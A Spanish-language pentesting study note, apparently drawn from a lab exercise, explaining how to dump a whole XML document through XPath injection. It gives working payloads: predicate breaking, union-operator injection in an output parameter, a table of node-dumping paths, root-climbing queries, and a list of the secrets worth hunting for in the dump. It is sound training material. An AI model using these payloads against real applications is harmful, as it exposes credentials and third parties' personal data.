---
tags:
  - Web/Red-Team
  - XPath
  - Pentesting/Explotacion
Descripción: "Volcar el documento XML con el operador unión, y por qué el parámetro que elige el campo de salida vale más que el de búsqueda"
Fecha de actualización: 2026-12-27
Nota previa: "[[02 - Bypass de autenticación con XPath]]"
Nota siguiente: "[[04 - Exfiltración avanzada (schema walking)]]"
Area: "[[XPath Injection.base|XPath Injection]]"
---

Más allá del bypass de login, la XPath injection permite **volcar el documento XML entero**, igual que una [[05 - Inyección UNION|SQLi UNION-based]] extrae tablas completas. La técnica base explota dos puntos a la vez: el predicado de búsqueda y —la clave, y lo que casi nadie mapea— el **campo de salida** de la consulta.

# Escenario: un buscador sobre XML

Un índice de calles envía dos parámetros GET: `q` con el término de búsqueda y `f` con el campo a mostrar (`fullstreetname` o `streetname`). La aplicación devuelve las calles que contienen la subcadena. De su comportamiento deducimos la consulta:

```xpath
/a/b/c[contains(d/text(), 'BAR')]/fullstreetname
```

> [!info]+ La profundidad del esquema es desconocida
> `/a/b/c` es una suposición: en caja negra no conocemos la ruta real ni la profundidad del XML. Aquí no importa porque vamos a volcar todo de golpe; cuando la salida está restringida, sí hay que descubrir el esquema paso a paso → [[04 - Exfiltración avanzada (schema walking)]].

# Confirmar la inyección en contexto de función

La entrada `q` cae **dentro** de `contains(d/text(), 'INPUT')`, así que para romper el contexto hay que cerrar el literal **y** el paréntesis de la función con `')` y reabrir con `(`:

```xpath
q = ') or ('1'='1
→  /a/b/c[contains(d/text(), '') or ('1'='1')]
```

<mark style="background: #ADCCFFA6;">El predicado pasa a ser universalmente `true`</mark> y la aplicación devuelve todas las calles: inyección confirmada. El detalle que lo hace funcionar es el **balanceo de paréntesis**: cierras uno (el de `contains`) y abres otro (el de tu condición), de modo que el `)` final de la consulta original sigue cuadrando.

```text
Original:   contains( d/text() , 'ENTRADA' )
                                  ↑ aquí entras
Inyectado:  contains( d/text() , ''  ) or ( '1'='1'  )
                                 └─┘ cierras lo tuyo    └ lo cierra el original
```

# Dos parámetros, dos inyecciones: la que importa es la de salida

<mark style="background: #FF5582A6;">El parámetro `f` no cae en un predicado: cae en la **ruta de nodo**</mark>, al final de la consulta. Y una ruta se puede extender con el operador unión `|` —el `UNION SELECT` de XPath— que concatena el resultado de dos consultas:

```http
GET /index.php?q=')+and+('1'='2&f=fullstreetname+|+//text() HTTP/1.1
Host: xpath-exfil.htb
```

La consulta resultante:

```xpath
/a/b/c[contains(d/text(), '') and ('1'='2')]/fullstreetname | //text()
```

La primera mitad no devuelve nada (`'1'='2'` es falso, anula el resultado legítimo), pero <mark style="background: #FFB86CA6;">`| //text()` devuelve **todos los nodos texto** del documento</mark> — exfiltración completa en una sola petición.

> [!important]+ Por qué se anula la primera mitad
> No es cosmético. Si dejas el predicado en `true`, la respuesta mezcla los resultados legítimos (cientos de calles) con el volcado, y tienes que buscar el dato a mano entre el ruido. <mark style="background: #8000E1A6;">Poner `('1'='2')` vacía la rama original y deja la respuesta conteniendo **solo** lo que inyectaste</mark> — la misma razón por la que en SQLi se usa `' AND 1=2 UNION SELECT`, y en command injection se usa `|| cmd` para descartar la salida del comando original.

## El repertorio de la ruta de salida

| Inyección en `f` | Qué devuelve |
| - | - |
| `f=x \| //text()` | todos los nodos texto del documento |
| `f=x \| //*` | todos los elementos (incluye estructura) |
| `f=x \| //@*` | **todos los atributos** — a menudo olvidados, y ahí viven los IDs y flags |
| `f=x \| //user/password/text()` | solo la rama que te interesa, si ya conoces el esquema |
| `f=x \| //comment()` | <mark style="background: #FFB86CA6;">los comentarios XML</mark> — credenciales viejas y notas de desarrollo |
| `f=x \| /*[1]/*[2]/*[1]/text()` | navegación por índices (ver [[04 - Exfiltración avanzada (schema walking)\|nota 04]]) |
| `f=x \| name(/*[1])` | el nombre del nodo raíz: el primer paso del esquema |

<mark style="background: #FFB8EBA6;">`//comment()` es el que más sorpresas da y el que nunca aparece en los cheatsheets</mark>: un `users.xml` suele arrastrar entradas comentadas de cuentas antiguas que siguen siendo válidas en otros sistemas.

# Alternativa: trepar al nodo raíz

Si solo controlamos `q` y no el campo de salida, forzamos la ruta a subir hasta la raíz con `..` y volcamos desde ahí:

```xpath
/a/b/c[contains(d/text(), '') or ('1'='1')]/../../..//text()
```

Cada `..` sube un nivel. Como no sabemos la profundidad, se tantea añadiendo uno cada vez hasta que la respuesta cambia de volumen. <mark style="background: #ADCCFFA6;">Un `..` de más no da error: en XPath, el padre de la raíz es el conjunto vacío</mark>, así que la consulta simplemente devuelve nada — lo que te dice que te pasaste.

# Qué buscar en el volcado

Un `//text()` sobre un XML de producción escupe miles de líneas. Lo que rinde, por orden:

1. **Rutas y nombres de nodo** que revelen el esquema: te permiten pasar de volcado bruto a consultas dirigidas.
2. **Nodos `password`, `hash`, `secret`, `token`, `key`, `connectionString`**.
3. **Comentarios** (`//comment()`): la basura que nadie borra.
4. **Atributos** (`//@*`): `id`, `role`, `admin="true"`, rutas de ficheros.
5. **Rutas del sistema de ficheros**: un `<logfile>/var/www/html/app/logs/</logfile>` te da la raíz del documento para un LFI posterior.

> [!success]+ Cuándo sabes que funcionó
> Cuando la respuesta pasa de listar calles a escupir el contenido íntegro del XML (usuarios, hashes, config…), la unión ha funcionado. Si la respuesta se queda **vacía** en vez de volcar, suele ser que la aplicación espera un único valor y rompe al recibir un node-set: prueba `string(//text())` o apunta a una rama concreta en vez de a todo.

> [!important]+ Dos ideas portables a cualquier XPath injection
> <mark style="background: #8000E1A6;">El operador `|` injerta una segunda consulta arbitraria, y `//text()` (o `//*`, o `//@*`) vuelca todo</mark>. La dificultad real aparece cuando la aplicación **no refleja** el resultado —sin campo de salida inyectable, o con la salida filtrada a un solo valor—: ahí toca reconstruir el documento nodo a nodo. Esa es la [[04 - Exfiltración avanzada (schema walking)|exfiltración avanzada]], y su versión sin salida visible es la [[05 - XPath ciega y basada en tiempo|explotación ciega]].

> [!danger]+ Alcance en bug bounty
> `| //text()` sobre un fichero de usuarios extrae **datos personales de terceros**. La mayoría de programas lo consideran fuera de alcance incluso cuando el bug está dentro. <mark style="background: #FF5582A6;">Demuestra la capacidad con un `name(/*[1])` o un `count(//user)` —que prueban la inyección sin extraer un solo dato personal— y para ahí</mark>. Es, además, un PoC más limpio para el triador.

> [!info]+ Fuentes
> Operador unión y ejes: [XPath 1.0 §3.3 y §2.2 (W3C)](https://www.w3.org/TR/1999/REC-xpath-19991116/#node-sets) · [PortSwigger — XPath injection](https://portswigger.net/web-security/xpath-injection) · [PayloadsAllTheThings — XPATH Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/XPATH%20Injection/).
